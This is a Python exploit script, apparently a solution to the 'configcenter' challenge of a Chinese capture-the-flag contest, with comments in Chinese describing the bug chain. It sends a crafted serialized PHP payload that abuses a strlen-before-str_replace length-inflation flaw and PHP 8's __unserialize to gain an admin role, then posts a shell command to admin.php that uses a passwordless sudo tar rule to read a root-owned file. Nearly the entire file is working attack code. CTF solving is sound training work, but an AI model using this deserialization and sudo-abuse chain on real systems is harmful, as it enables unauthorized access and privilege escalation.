#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
configcenter —— 第六届「长城杯」暨京津冀蒙初赛（2026-09-13）

来源：微信公众号「玄网安全」oPis 初赛题解
      https://zone.ci/secarticles/wx/574791.html

漏洞链：
  1) api/restore.php 先 strlen() 后 str_replace()  => 反序列化长度膨胀
  2) User 类同时有 __wakeup / __unserialize，PHP8 只走后者 => role 保住 admin
  3) admin.php 提供 cmd 参数，sudo NOPASSWD: /usr/bin/tar 读 /root/flag.txt
"""

import re
import sys

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://TARGET"


def stage1_become_admin(s):
    """str_replace('x','xy') 长度膨胀 + __unserialize 覆盖 role"""
    # 注入段，故意不含 'x'
    B = ';s:4:"data";O:4:"User":1:{s:4:"role";s:5:"admin";}}'
    # k 个 'x' 保证 strlen($note) == 1+len(B)，过滤后膨胀到 2k，解析器读到一半就收尾
    note = ("x" * (1 + len(B))) + '"' + B
    r = s.post(f"{BASE}/api/restore.php", data={"note": note, "data": "whatever"}, timeout=15)
    print(f"[1] restore.php -> {r.status_code} {r.text[:200]}")
    return r


def stage2_read_flag(s):
    """sudo tar 读 /root/flag.txt，再用 tar -xOf 吐到 stdout"""
    cmd = "sudo tar -cf /tmp/f.tar /root/flag.txt && tar -xOf /tmp/f.tar"
    r = s.post(f"{BASE}/admin.php", data={"cmd": cmd}, timeout=20)
    print(f"[2] admin.php -> {r.status_code}")
    hits = re.findall(r"flag\{[^}]+\}", r.text)
    if hits:
        for h in hits:
            print("FLAG:", h)
    else:
        print(r.text[:800])
    return hits


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0"
    stage1_become_admin(s)
    stage2_read_flag(s)


if __name__ == "__main__":
    main()
